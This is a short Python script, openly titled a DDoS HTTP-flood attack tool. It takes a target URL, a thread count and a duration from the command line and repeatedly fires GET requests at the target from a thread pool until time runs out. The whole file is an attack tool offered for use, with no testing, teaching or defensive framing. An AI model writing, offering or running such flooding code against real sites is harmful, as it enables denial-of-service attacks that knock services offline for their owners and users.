#!/usr/bin/env python3
# Simple DDoS Attack Script (HTTP Flood)
import requests, threading, sys, time
from concurrent.futures import ThreadPoolExecutor
def ddos_attack(target_url):
    try:
        response = requests.get(target_url)
        print(f"Request sent: Status {response.status_code}")
    except Exception as e:
        print(f"Error on request: {e}")
def start_attack(url, threads=10, duration=60):
    start_time = time.time()
    
    # Create multiple threads
    with ThreadPoolExecutor(max_workers=threads) as executor:
        while True:
            if (time.time() - start_time > duration): break
            for _ in range(threads):
                executor.submit(ddos_attack, url)
def main():
    if len(sys.argv) != 4:
        print("Usage: python ddos.py <target_url> <num_threads> <duration_seconds>")
        sys.exit(1)
    
    target_url = sys.argv[1]
    threads = int(sys.argv[2])
    duration = float(sys.argv[3])
    start_attack(target_url, threads, duration)
if __name__ == "__main__":
    main()
